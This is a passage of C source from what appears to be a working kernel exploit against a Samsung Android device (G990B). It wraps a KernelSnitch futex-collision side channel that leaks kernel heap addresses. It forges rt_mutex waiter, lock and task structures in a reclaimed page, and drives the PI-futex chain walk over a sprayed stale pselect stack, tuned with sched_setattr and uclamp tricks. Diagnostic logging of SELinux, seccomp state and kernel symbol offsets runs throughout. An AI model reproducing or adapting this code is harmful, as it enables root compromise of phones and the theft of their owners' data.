#include "common.h"
#include "kernelsnitch/kernelsnitch.h"

#if defined(RMG_DIAG_COW_SEND_TRACE) && RMG_DIAG_COW_SEND_TRACE
#if !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE
#error "COW send tracing requires COW_TRACE"
#endif
#if (!defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY) && \
    (!defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY)
#error "COW send tracing requires COW_ONLY or guarded PI/uclamp probe"
#endif
#endif

#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
#if defined(RMG_DIAG_LOAD_ONLY) && RMG_DIAG_LOAD_ONLY
#define RMG_DIAG_CHECKPOINT_PATH \
  "/data/local/tmp/rmg-load-only-r9q-G990B-20261125.log"
#else
#define RMG_DIAG_CHECKPOINT_PATH \
  "/data/local/tmp/rmg-pipe-oracle-checkpoint.log"
#endif
static atomic_int rmg_diag_checkpoint_deferred;

static int rmg_diag_checkpoint_write(int truncate_file, const char *stage,
                                     unsigned long long value1,
                                     unsigned long long value2,
                                     const char *text) {
  int flags = O_WRONLY | O_CREAT | O_CLOEXEC | (truncate_file ? O_TRUNC : O_APPEND);
  int fd = open(RMG_DIAG_CHECKPOINT_PATH, flags, 0666);
  if (fd < 0)
    return -1;

  struct timespec ts = {0};
  clock_gettime(CLOCK_MONOTONIC, &ts);
  char line[512];
  int len;
  if (text && *text) {
    char safe_text[256];
    size_t i = 0;
    for (; text[i] && i + 1 < sizeof(safe_text); i++) {
      char c = text[i];
      int allowed = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                    (c >= '0' && c <= '9') || c == '_' || c == '-' ||
                    c == '.' || c == ',' || c == '=' || c == ':' ||
                    c == '/';
      safe_text[i] = allowed ? c : '_';
    }
    safe_text[i] = '\0';
    len = snprintf(line, sizeof(line),
                   "%lld.%03ld stage=%s a=%llu b=%llu text=%s\n",
                   (long long)ts.tv_sec, ts.tv_nsec / 1000000, stage,
                   value1, value2, safe_text);
  } else {
    len = snprintf(line, sizeof(line),
                   "%lld.%03ld stage=%s a=%llu b=%llu\n",
                   (long long)ts.tv_sec, ts.tv_nsec / 1000000, stage,
                   value1, value2);
  }
  int result = -1;
  if (len > 0 && (size_t)len < sizeof(line)) {
    size_t written = 0;
    while (written < (size_t)len) {
      ssize_t n = write(fd, line + written, (size_t)len - written);
      if (n < 0 && errno == EINTR)
        continue;
      if (n <= 0)
        goto out;
      written += (size_t)n;
    }
    result = fdatasync(fd);
  }
out:
  close(fd);
  return result;
}

void rmg_diag_checkpoint_reset(void) {
  atomic_store_explicit(&rmg_diag_checkpoint_deferred, 0,
                        memory_order_release);
  if (rmg_diag_checkpoint_write(1, "run-start", 0, 0, NULL) != 0) {
    int saved_errno = errno;
    fprintf(stderr, "durable checkpoint write failed stage=run-start errno=%d\n",
            saved_errno);
    fflush(stderr);
  }
}

void rmg_diag_checkpoint_defer(int defer) {
  atomic_store_explicit(&rmg_diag_checkpoint_deferred, defer != 0,
                        memory_order_release);
}

void rmg_diag_checkpoint(const char *stage, unsigned long long value1,
                         unsigned long long value2) {
  if (atomic_load_explicit(&rmg_diag_checkpoint_deferred,
                           memory_order_acquire))
    return;
  if (rmg_diag_checkpoint_write(0, stage, value1, value2, NULL) != 0) {
    int saved_errno = errno;
    fprintf(stderr, "durable checkpoint write failed stage=%s errno=%d\n",
            stage, saved_errno);
    fflush(stderr);
  }
}

void rmg_diag_checkpoint_text(const char *stage, unsigned long long value1,
                              unsigned long long value2, const char *text) {
  if (atomic_load_explicit(&rmg_diag_checkpoint_deferred,
                           memory_order_acquire))
    return;
  if (rmg_diag_checkpoint_write(0, stage, value1, value2, text) != 0) {
    int saved_errno = errno;
    fprintf(stderr,
            "durable checkpoint write failed stage=%s errno=%d\n",
            stage, saved_errno);
    fflush(stderr);
  }
}

void rmg_diag_checkpoint_force(const char *stage,
                               unsigned long long value1,
                               unsigned long long value2) {
  if (rmg_diag_checkpoint_write(0, stage, value1, value2, NULL) != 0) {
    int saved_errno = errno;
    fprintf(stderr,
            "durable checkpoint write failed stage=%s errno=%d\n",
            stage, saved_errno);
    fflush(stderr);
  }
}

void rmg_diag_checkpoint_text_force(const char *stage,
                                    unsigned long long value1,
                                    unsigned long long value2,
                                    const char *text) {
  if (rmg_diag_checkpoint_write(0, stage, value1, value2, text) != 0) {
    int saved_errno = errno;
    fprintf(stderr,
            "durable checkpoint write failed stage=%s errno=%d\n",
            stage, saved_errno);
    fflush(stderr);
  }
}
#endif

void rmg_diag_thread_affinity_snapshot(const char *role, int route_attempt,
                                       int requested_cpu, int selected_cpu,
                                       int pin_errno) {
#if RMG_DIAG_THREAD_AFFINITY_TRACE
  int saved_errno = errno;
  cpu_set_t effective;
  CPU_ZERO(&effective);
  errno = 0;
  int affinity_ret = sched_getaffinity(0, sizeof(effective), &effective);
  int affinity_errno = affinity_ret == 0 ? 0 : errno;
  errno = 0;
  int sched_cpu = sched_getcpu();
  int cpu_errno = sched_cpu < 0 ? errno : 0;
  unsigned long long effective_mask = 0;
  if (affinity_ret == 0) {
    for (int cpu = 0; cpu < 64 && cpu < CPU_SETSIZE; cpu++) {
      if (CPU_ISSET(cpu, &effective))
        effective_mask |= 1ULL << cpu;
    }
  }
  int tid = (int)syscall(SYS_gettid);
  char snapshot[320];
  snprintf(snapshot, sizeof(snapshot),
           "role=%s route=%d tid=%d requested=%d selected=%d pin_errno=%d "
           "sched_cpu=%d cpu_errno=%d affinity=%d/%d mask=%016llx",
           role, route_attempt, tid, requested_cpu, selected_cpu, pin_errno,
           sched_cpu, cpu_errno, affinity_ret, affinity_errno, effective_mask);
  pr_info("RMG_THREAD_AFFINITY %s\n", snapshot);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text("thread-affinity",
                           (unsigned long long)(unsigned int)route_attempt,
                           (unsigned long long)(unsigned int)tid, snapshot);
#endif
  errno = saved_errno;
#else
  (void)role;
  (void)route_attempt;
  (void)requested_cpu;
  (void)selected_cpu;
  (void)pin_errno;
#endif
}

#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
static uint64_t controlled_mm_timing_now_ns(void) {
  int saved_errno = errno;
  struct timespec ts = {0};
  if (clock_gettime(CLOCK_MONOTONIC, &ts) != 0) {
    errno = saved_errno;
    return 0;
  }
  errno = saved_errno;
  return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}

static uint64_t controlled_mm_timing_lap_us(uint64_t *started_ns) {
  uint64_t now_ns = controlled_mm_timing_now_ns();
  uint64_t elapsed_us = *started_ns && now_ns >= *started_ns
      ? (now_ns - *started_ns) / 1000ULL : 0;
  *started_ns = now_ns;
  return elapsed_us;
}

static uint64_t controlled_mm_timing_elapsed_us(uint64_t started_ns) {
  uint64_t now_ns = controlled_mm_timing_now_ns();
  return started_ns && now_ns >= started_ns
      ? (now_ns - started_ns) / 1000ULL : 0;
}

static void controlled_mm_timing_checkpoint(
    int attempt, int pass, int hinted, uint64_t setup_us,
    uint64_t clone_us, uint64_t memfd_us, uint64_t wait_us,
    uint64_t child_span_us, uint64_t collision_us, uint64_t hint_match_us,
    uint64_t brute_force_us, uint64_t cleanup_us, uint64_t total_us,
    int wait_ok, int collision_ok, int result_fd) {
  int saved_errno = errno;
  char text[256];
  int len = snprintf(
      text, sizeof(text),
      "h=%d,s=%llu,c=%llu,m=%llu,w=%llu,span=%llu,x=%llu,hm=%llu,bf=%llu,cl=%llu,t=%llu,wo=%d,co=%d,fd=%d",
      hinted, (unsigned long long)setup_us,
      (unsigned long long)clone_us, (unsigned long long)memfd_us,
      (unsigned long long)wait_us, (unsigned long long)child_span_us,
      (unsigned long long)collision_us,
      (unsigned long long)hint_match_us,
      (unsigned long long)brute_force_us,
      (unsigned long long)cleanup_us, (unsigned long long)total_us,
      wait_ok, collision_ok, result_fd);
  if (len > 0 && (size_t)len < sizeof(text))
    rmg_diag_checkpoint_text("mmcollect-pass-timing", attempt, pass, text);
  else
    rmg_diag_checkpoint_text("mmcollect-pass-timing", attempt, pass,
                             "format_error");
  errno = saved_errno;
}
#endif

static struct kernelsnitch_shared_state *ks;
static size_t mm_objs_per_slab;
static unsigned char *skb_buf;
static int reclaim_sv[2] = {-1, -1};
#define CONTROLLED_RECLAIM_RETAINED_FD_MAX 1024
static int controlled_reclaim_retained_fds[CONTROLLED_RECLAIM_RETAINED_FD_MAX];
static size_t controlled_reclaim_retained_fd_count;
static struct mm_ctx prepare_ctx;
static struct mm_ctx spray_ctx;
static struct mm_ctx pre_ctx;
static struct mm_ctx post_ctx;
static pid_t child_leak;
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
static int mm_diag_active;
static int mm_diag_attempt;
static int mm_diag_pass;

static uint64_t mm_diag_now_ms(void) {
  struct timespec ts;
  if (clock_gettime(CLOCK_MONOTONIC, &ts) != 0)
    return 0;
  return (uint64_t)ts.tv_sec * 1000 + (uint64_t)ts.tv_nsec / 1000000;
}
#endif

static int controlled_uring_prewarm(void);
static void controlled_uring_finish_prewarm(void);
static int controlled_spectrum_reclaim(void);

struct mm_slabinfo {
  unsigned long active_objs;
  unsigned long num_objs;
  unsigned long object_size;
  unsigned long objects_per_slab;
  unsigned long pages_per_slab;
  unsigned long active_slabs;
  unsigned long num_slabs;
};

static int read_mm_slabinfo(struct mm_slabinfo *info) {
  FILE *fp = fopen("/proc/slabinfo", "re");
  if (!fp)
    return 0;

  char line[512];
  int found = 0;
  while (fgets(line, sizeof(line), fp)) {
    if (strncmp(line, "mm_struct ", 10) != 0)
      continue;
    found = sscanf(
        line,
        "mm_struct %lu %lu %lu %lu %lu : tunables %*lu %*lu %*lu : slabdata %lu %lu %*lu",
        &info->active_objs, &info->num_objs, &info->object_size,
        &info->objects_per_slab, &info->pages_per_slab,
        &info->active_slabs, &info->num_slabs) == 7;
    break;
  }
  fclose(fp);
  return found;
}

#if RMG_DIAG_CONTROLLED_MM_RESOURCE_TRACE
static int count_numeric_directory_entries(const char *path,
                                           unsigned long *count_out) {
  DIR *dir = opendir(path);
  if (!dir)
    return 0;

  unsigned long count = 0;
  errno = 0;
  struct dirent *entry;
  while ((entry = readdir(dir)) != NULL) {
    const unsigned char *name = (const unsigned char *)entry->d_name;
    if (!name[0])
      continue;
    int numeric = 1;
    for (const unsigned char *ch = name; *ch; ch++) {
      if (*ch < '0' || *ch > '9') {
        numeric = 0;
        break;
      }
    }
    if (numeric)
      count++;
  }
  int read_error = errno;
  int close_error = closedir(dir);
  if (read_error || close_error != 0)
    return 0;

  *count_out = count;
  return 1;
}

static void mm_diag_resource_checkpoint(const char *stage) {
  unsigned long processes = 0;
  unsigned long fds = 0;
  int proc_ok = count_numeric_directory_entries("/proc", &processes);
  int fd_ok = count_numeric_directory_entries("/proc/self/fd", &fds);
  /* The /proc/self/fd directory stream contributes one entry of its own. */
  if (fd_ok && fds > 0)
    fds--;

  struct mm_slabinfo slab = {0};
  int slab_ok = read_mm_slabinfo(&slab);
  char details[192];
  snprintf(details, sizeof(details),
           "proc_ok=%d,fd_ok=%d,slab_ok=%d,mm_active=%lu,mm_objects=%lu,mm_slabs=%lu",
           proc_ok, fd_ok, slab_ok, slab.active_objs, slab.num_objs,
           slab.num_slabs);
  pr_info("mmcollect resources stage=%s proc_ok=%d processes=%lu fd_ok=%d fds=%lu slab_ok=%d mm_active=%lu mm_objects=%lu mm_slabs=%lu\n",
          stage, proc_ok, processes, fd_ok, fds, slab_ok,
          slab.active_objs, slab.num_objs, slab.num_slabs);
  rmg_diag_checkpoint_text(stage, processes, fds, details);
}
#endif

#if RMG_DIAG_CONTROLLED_MM_CLOSE_TRACE
static void mm_diag_close_progress(const char *role, size_t index, int fd,
                                   int close_result, int close_errno) {
  struct mm_slabinfo slab = {0};
  int slab_ok = read_mm_slabinfo(&slab);
  char details[192];
  snprintf(details, sizeof(details),
           "role=%s,fd=%d,close_result=%d,close_errno=%d,slab_ok=%d,mm_active=%lu,mm_objects=%lu,mm_slabs=%lu",
           role, fd, close_result, close_errno, slab_ok, slab.active_objs,
           slab.num_objs, slab.num_slabs);
  pr_info("mmcollect close-progress role=%s index=%zu fd=%d result=%d errno=%d slab_ok=%d mm_active=%lu mm_objects=%lu mm_slabs=%lu\n",
          role, index, fd, close_result, close_errno, slab_ok,
          slab.active_objs, slab.num_objs, slab.num_slabs);
  rmg_diag_checkpoint_text("mmcollect-close-progress", index,
                           (unsigned long long)(unsigned int)fd, details);
}
#endif

#if RMG_DIAG_CONTROLLED_MM_IMMEDIATE_CLOSE
static size_t mm_diag_immediate_close_count;
static size_t mm_diag_immediate_close_failures;

static int controlled_mm_immediate_close(const char *role, size_t index,
                                         int fd, int *close_errno_out) {
  int close_result = close(fd);
  int close_errno = close_result == 0 ? 0 : errno;
  if (close_errno_out)
    *close_errno_out = close_errno;
  if (fd >= 0) {
    mm_diag_immediate_close_count++;
    if (close_result != 0)
      mm_diag_immediate_close_failures++;
  }
#if RMG_DIAG_CONTROLLED_MM_CLOSE_TRACE
  if (fd >= 0)
    mm_diag_close_progress(role, index, fd, close_result, close_errno);
#endif
  return close_result;
}
#endif

unsigned long controlled_mm_slab_count(void) {
  struct mm_slabinfo info = {0};
  return read_mm_slabinfo(&info) ? info.num_slabs : 0;
}

#if defined(APP_PAYLOAD) && APP_PAYLOAD && \
    defined(SLIDE_P0_OFFSET_CANDIDATES)
static const uintptr_t slide_bank_offsets[] = {
  SLIDE_P0_OFFSET_CANDIDATES
};
static uintptr_t slide_bank_payload_base;
static uintptr_t slide_bank_parents[SLIDE_BANK_SLOTS];
static uintptr_t slide_bank_targets[SLIDE_BANK_SLOTS];

_Static_assert(
    SLIDE_BANK_TASK_OFF + (SLIDE_BANK_SLOTS - 1) * SLIDE_BANK_TASK_STRIDE +
            FAKE_TASK_PI_BLOCKED_ON_OFF + sizeof(uint64_t) <=
        SLIDE_BANK_LOCK_OFF,
    "slide task bank overlaps lock bank");
_Static_assert(
    SLIDE_BANK_LOCK_OFF + (SLIDE_BANK_SLOTS - 1) * SLIDE_BANK_SLOT_STRIDE +
            SLIDE_BANK_WAITER_OFF + FAKE_WAITER_LAYOUT_SIZE <=
        ORDER3_SIZE,
    "slide lock bank exceeds reclaimed page");
#endif

uintptr_t page_base;
uintptr_t fake_lock;
uintptr_t fake_w0;
uintptr_t fake_task;
uintptr_t fake_parent;
uintptr_t fake_right;
uintptr_t fake_left;
uintptr_t fake_fops;
uintptr_t binwrite_target;
uintptr_t slide_p0_offset;
uintptr_t slide_oracle_parent;
uintptr_t slide_oracle_target;
uintptr_t p0_gate_page_struct;
uintptr_t p0_probe_page_struct;
char ashmem_path[256] = "/dev/ashmem";

static void put_fake_waiter(unsigned char *payload, size_t waiter_off,
                            uintptr_t tree_parent, uintptr_t tree_right,
                            uintptr_t tree_left, uintptr_t pi_parent,
                            uintptr_t pi_right, uintptr_t pi_left,
                            uintptr_t task, uintptr_t lock,
                            uint32_t priority) {
  put64(payload, waiter_off + 0x00, tree_parent);
  put64(payload, waiter_off + 0x08, tree_right);
  put64(payload, waiter_off + 0x10, tree_left);
#if LEGACY_RT_MUTEX_WAITER || COMPACT_RT_MUTEX_WAITER
  put64(payload, waiter_off + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x00,
        pi_parent);
  put64(payload, waiter_off + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08, pi_right);
  put64(payload, waiter_off + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, pi_left);
  put64(payload, waiter_off + FAKE_WAITER_TASK_OFF, task);
  put64(payload, waiter_off + FAKE_WAITER_LOCK_OFF, lock);
#if COMPACT_RT_MUTEX_WAITER
  put32(payload, waiter_off + FAKE_WAITER_WAKE_STATE_OFF, 0);
#endif
  put32(payload, waiter_off + FAKE_WAITER_PRIO_OFF, priority);
  put64(payload, waiter_off + FAKE_WAITER_DEADLINE_OFF, 0);
#if COMPACT_RT_MUTEX_WAITER
  put64(payload, waiter_off + FAKE_WAITER_WW_CTX_OFF, 0);
#endif
#else
  put32(payload, waiter_off + FAKE_WAITER_TREE_PRIO_OFF, priority);
  put64(payload, waiter_off + FAKE_WAITER_TREE_DEADLINE_OFF, 0);
  put64(payload, waiter_off + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x00,
        pi_parent);
  put64(payload, waiter_off + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08, pi_right);
  put64(payload, waiter_off + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, pi_left);
  put32(payload, waiter_off + FAKE_WAITER_PI_TREE_PRIO_OFF, priority);
  put64(payload, waiter_off + FAKE_WAITER_PI_TREE_DEADLINE_OFF, 0);
  put64(payload, waiter_off + FAKE_WAITER_TASK_OFF, task);
  put64(payload, waiter_off + FAKE_WAITER_LOCK_OFF, lock);
  put32(payload, waiter_off + FAKE_WAITER_WAKE_STATE_OFF, 0);
  put64(payload, waiter_off + FAKE_WAITER_WW_CTX_OFF, 0);
#endif
}

#if defined(APP_PAYLOAD) && APP_PAYLOAD && \
    defined(SLIDE_P0_OFFSET_CANDIDATES)
int select_slide_payload_slot(uintptr_t offset) {
  if (!slide_bank_payload_base) {
    return 0;
  }
  for (size_t i = 0;
       i < sizeof(slide_bank_offsets) / sizeof(slide_bank_offsets[0]); i++) {
    if (slide_bank_offsets[i] != offset) {
      continue;
    }
#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
    return select_slide_payload_index(1);
#else
    return select_slide_payload_index(i);
#endif
  }
  return 0;
}

int select_slide_payload_index(size_t index) {
  if (!slide_bank_payload_base || index >= SLIDE_BANK_SLOTS) {
    return 0;
  }
  fake_task = slide_bank_payload_base + SLIDE_BANK_TASK_OFF +
              index * SLIDE_BANK_TASK_STRIDE;
  fake_lock = slide_bank_payload_base + SLIDE_BANK_LOCK_OFF +
              index * SLIDE_BANK_SLOT_STRIDE;
  fake_w0 = fake_lock + SLIDE_BANK_WAITER_OFF;
  slide_oracle_parent = slide_bank_parents[index];
  slide_oracle_target = slide_bank_targets[index];
  return 1;
}

static void put_slide_bank_entry(unsigned char *p, uintptr_t payload_base,
                                 size_t slot, uintptr_t parent,
                                 uintptr_t target) {
  size_t task_off = SLIDE_BANK_TASK_OFF + slot * SLIDE_BANK_TASK_STRIDE;
  size_t lock_off = SLIDE_BANK_LOCK_OFF + slot * SLIDE_BANK_SLOT_STRIDE;
  size_t waiter_off = lock_off + SLIDE_BANK_WAITER_OFF;
  uintptr_t task = payload_base + task_off;
  uintptr_t lock = payload_base + lock_off;
  uintptr_t waiter = payload_base + waiter_off;

  put32(p, lock_off + 0x00, 0);
  put64(p, lock_off + 0x08, waiter);
  put64(p, lock_off + 0x10, waiter);
  put64(p, lock_off + 0x18, SLIDE_LOCK_OWNER_VALUE);
  put_fake_waiter(p, waiter_off, 1, 0, 0, parent, 0, target, task, lock,
                  SLIDE_FAKE_WAITER_PRIO);
  put32(p, task_off + FAKE_TASK_USAGE_OFF, 0x100);
  put32(p, task_off + FAKE_TASK_PRIO_OFF, FAKE_TASK_PRIO);
  put32(p, task_off + FAKE_TASK_NORMAL_PRIO_OFF, FAKE_TASK_PRIO);
  put64(p, task_off + FAKE_TASK_TASK_GROUP_OFF, 0);
  put32(p, task_off + FAKE_TASK_PI_LOCK_OFF, 0);
  put64(p, task_off + FAKE_TASK_PI_WAITERS_OFF,
        waiter + FAKE_WAITER_PI_TREE_ENTRY_OFF);
  put64(p, task_off + FAKE_TASK_PI_WAITERS_OFF + 0x08,
        waiter + FAKE_WAITER_PI_TREE_ENTRY_OFF);
  put64(p, task_off + FAKE_TASK_PI_TOP_TASK_OFF, task);
  put64(p, task_off + FAKE_TASK_PI_BLOCKED_ON_OFF, 0);
}
#endif

void setup_kernelsnitch(void) {
  int cpu_count = (int)sysconf(_SC_NPROCESSORS_ONLN);
#if defined(APP_PAYLOAD) && APP_PAYLOAD
  /* verbose=1 on app builds: expose collision finding / bruteforce
   * progress in logcat while diagnosing the o1q KernelSnitch leak. */
  ks = kernelsnitch_setup(
      MM_STRUCT_SZ, MM_ORDER, cpu_count, KSNITCH_COLLISIONS, 1, 0);
#else
  ks = kernelsnitch_setup(
      MM_STRUCT_SZ, MM_ORDER, cpu_count, KSNITCH_COLLISIONS, 0, 0);
#endif
#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
  kernelsnitch_set_profile(
      ks, SLIDE_KSNITCH_APPENDED_FUTEXES,
      SLIDE_KSNITCH_REPEAT_MEASUREMENT,
      SLIDE_KSNITCH_AVERAGE);
#endif
}

int kernelsnitch_collisions_ready(void) {
  return kernelsnitch_found_collisions(ks);
}

void run_kernelsnitch_bruteforce(void) {
  kernelsnitch_bruteforce(ks);
}

uintptr_t cleanup_kernelsnitch(void) {
  uintptr_t leaked = kernelsnitch_cleanup(ks);
  ks = NULL;
  return leaked;
}

void read_first_line(const char *path, char *buf, size_t len) {
  if (!len) {
    return;
  }
  snprintf(buf, len, "unreadable");
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return;
  }
  ssize_t n = read(fd, buf, len - 1);
  int saved_errno = errno;
  close(fd);
  if (n <= 0) {
    errno = saved_errno;
    snprintf(buf, len, "unreadable");
    return;
  }
  buf[n] = 0;
  buf[strcspn(buf, "\r\n")] = 0;
}

void log_startup_context(void) {
  char attr[256];
  char enforce[32];
  char status[4096];
  char limits[160] = "NoNewPrivs=? Seccomp=? Seccomp_filters=?";
  read_first_line("/proc/self/attr/current", attr, sizeof(attr));
  read_first_line("/sys/fs/selinux/enforce", enforce, sizeof(enforce));
  int fd = open("/proc/self/status", O_RDONLY | O_CLOEXEC);
  if (fd >= 0) {
    ssize_t n = read(fd, status, sizeof(status) - 1);
    close(fd);
    if (n > 0) {
      status[n] = 0;
      const char *names[] = {"NoNewPrivs:", "Seccomp:", "Seccomp_filters:"};
      char values[3][32] = {"?", "?", "?"};
      for (size_t i = 0; i < 3; i++) {
        char *p = strstr(status, names[i]);
        if (p) {
          p += strlen(names[i]);
          while (*p == '\t' || *p == ' ') {
            p++;
          }
          size_t len = strcspn(p, "\r\n");
          if (len >= sizeof(values[i])) {
            len = sizeof(values[i]) - 1;
          }
          memcpy(values[i], p, len);
          values[i][len] = 0;
        }
      }
      snprintf(limits, sizeof(limits), "NoNewPrivs=%s Seccomp=%s "
               "Seccomp_filters=%s", values[0], values[1], values[2]);
    }
  }
  pr_success("startup context pid=%d uid=%u euid=%u gid=%u egid=%u attr=%s enforce=%s\n",
             getpid(), getuid(), geteuid(), getgid(), getegid(), attr,
             enforce);
  pr_success("startup limits pid=%d %s\n", getpid(), limits);
  pr_success("build config pid=%d label=%s slide=pselect main=pselect\n",
             getpid(), BUILD_VARIANT_LABEL);
  pr_success("p0 profile pid=%d phys_offset=%016llx kernel_phys_load=%016llx "
             "delta=%016llx slide_logger=%016llx bootid_data=%016llx "
             "init_task=%016llx root_tg=%016llx sysctl_bootid=%016llx\n",
             getpid(), (unsigned long long)P0_PHYS_OFFSET,
             (unsigned long long)P0_KERNEL_PHYS_LOAD,
             (unsigned long long)P0_KERNEL_PHYS_DELTA,
             (unsigned long long)SLIDE_NFULNL_LOGGER_NAME,
             (unsigned long long)SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR,
             (unsigned long long)SLIDE_INIT_TASK,
             (unsigned long long)SLIDE_ROOT_TASK_GROUP,
             (unsigned long long)SLIDE_SYSCTL_BOOTID);
}

void disable_rseq_for_thread(void) {
  return;
}

long futex_op(uint32_t *uaddr, int op, uint32_t val,
              const struct timespec *timeout, uint32_t *uaddr2,
              uint32_t val3) {
#if RMG_DIAG_PI_FUTEX_CALL_TRACE && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  const unsigned int command = (unsigned int)op & FUTEX_CMD_MASK;
  const char *command_name = NULL;
  switch (command) {
    case FUTEX_LOCK_PI:
      command_name = "FUTEX_LOCK_PI";
      break;
    case FUTEX_UNLOCK_PI:
      command_name = "FUTEX_UNLOCK_PI";
      break;
    case FUTEX_WAIT_REQUEUE_PI:
      command_name = "FUTEX_WAIT_REQUEUE_PI";
      break;
    case FUTEX_CMP_REQUEUE_PI:
      command_name = "FUTEX_CMP_REQUEUE_PI";
      break;
    default:
      break;
  }
  if (command_name != NULL) {
    const int saved_errno = errno;
    const unsigned long long tid =
        (unsigned long long)(unsigned int)syscall(SYS_gettid);
    const unsigned long long caller_pc =
        (unsigned long long)(uintptr_t)__builtin_return_address(0);
    char trace[256];
    snprintf(trace, sizeof(trace),
             "op=%s,cmd=%u,flags=%u,uaddr=%p,uaddr2=%p,val=%u,val3=%u,timeout=%p",
             command_name, command, (unsigned int)op & ~FUTEX_CMD_MASK,
             (void *)uaddr, (void *)uaddr2, val, val3, (const void *)timeout);
    rmg_diag_checkpoint_text_force("pi-futex-enter", tid, caller_pc, trace);
    errno = saved_errno;

    const long result =
        syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val3);
    const int syscall_errno = errno;
    snprintf(trace, sizeof(trace),
             "op=%s,cmd=%u,flags=%u,uaddr=%p,uaddr2=%p,val=%u,val3=%u,ret=%ld,errno=%d",
             command_name, command, (unsigned int)op & ~FUTEX_CMD_MASK,
             (void *)uaddr, (void *)uaddr2, val, val3, result,
             syscall_errno);
    rmg_diag_checkpoint_text_force("pi-futex-exit", tid, caller_pc, trace);
    errno = syscall_errno;
    return result;
  }
#endif
  return syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val3);
}

long sched_setattr_tid(int tid, int nice_value) {
  struct local_sched_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  attr.sched_policy = SCHED_BATCH;
  attr.sched_nice = nice_value;
  return syscall(SYS_sched_setattr, tid, &attr, 0);
}

long sched_setattr_tid_nochange(int tid) {
  /* Re-apply the target's CURRENT policy/nice/flags/uclamp to avoid a class
   * or nice change that can reschedule a task on another CPU and overwrite
   * the stale stack. On this kernel, however, unchanged policy/nice with no
   * util-clamp flag takes __sched_setscheduler()'s early return before
   * rt_mutex_adjust_pi(). A successful call here is not evidence that the
   * PI-chain walk ran; callers must verify the route's rb-tree canary.
   *
   * A class or nice CHANGE on a task that is RUNNING on another CPU forces
   * resched_curr -> a resched IPI to that CPU. The target then takes the
   * IPI in userspace, gets need_resched set, and the IRQ return path runs
   * schedule() on its own kernel stack - whose frames overwrite the stale
   * pselect spray the walk is about to read (observed as two identical
   * rtmutex_common.h:60 BUG panics: the walk read W->lock = a frame pointer
   * left by the schedule/IPI frames instead of the sprayed fake_lock). */
  struct local_sched_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  errno = 0;
  long get_ret = syscall(SYS_sched_getattr, tid, &attr, sizeof(attr), 0);
  int get_errno = errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("sched-nochange-getattr", (unsigned long long)get_ret,
                      (unsigned long long)get_errno);
#endif
  if (get_ret != 0) {
    errno = get_errno;
    return -1;
  }
  attr.size = sizeof(attr);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("sched-nochange-setattr-enter", tid,
                      (unsigned long long)attr.sched_policy);
#endif
  errno = 0;
  long set_ret = syscall(SYS_sched_setattr, tid, &attr, 0);
  int set_errno = errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("sched-nochange-setattr-return",
                      (unsigned long long)set_ret,
                      (unsigned long long)set_errno);
#endif
  errno = set_errno;
  return set_ret;
}

long sched_setattr_tid_uclamp_nochange(
    int tid, struct sched_uclamp_call_trace *trace) {
  /* Include UTIL_CLAMP flags so the G990B kernel does not take its
   * unchanged-policy early return before rt_mutex_adjust_pi(). The optional
   * nice-step build changes nice by +1 to test whether equal waiter/task
   * priorities are causing rt_mutex_adjust_pi() to return before walking the
   * PI chain. This diagnostic remains behind compile-time guards. */
  const uint64_t sched_flag_util_clamp_min = 1ULL << 5;
  const uint64_t sched_flag_util_clamp_max = 1ULL << 6;
  const uint32_t sched_capacity_scale = 1024;
  struct local_sched_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  errno = 0;
  long get_ret = syscall(SYS_sched_getattr, tid, &attr, sizeof(attr), 0);
  int get_errno = errno;
  if (trace) {
    trace->get_ret = get_ret;
    trace->get_errno = get_errno;
    trace->sched_policy = attr.sched_policy;
    trace->sched_nice = attr.sched_nice;
    trace->sched_flags_before = attr.sched_flags;
    trace->sched_util_min = attr.sched_util_min;
    trace->sched_util_max = attr.sched_util_max;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("sched-uclamp-getattr", (unsigned long long)get_ret,
                      (unsigned long long)get_errno);
  rmg_diag_checkpoint("sched-uclamp-current", attr.sched_util_min,
                      attr.sched_util_max);
#endif
  if (get_ret != 0) {
    errno = get_errno;
    return -1;
  }
  if (attr.sched_util_min > attr.sched_util_max ||
      attr.sched_util_max > sched_capacity_scale) {
    errno = EINVAL;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("sched-uclamp-values-invalid",
                        attr.sched_util_min, attr.sched_util_max);
#endif
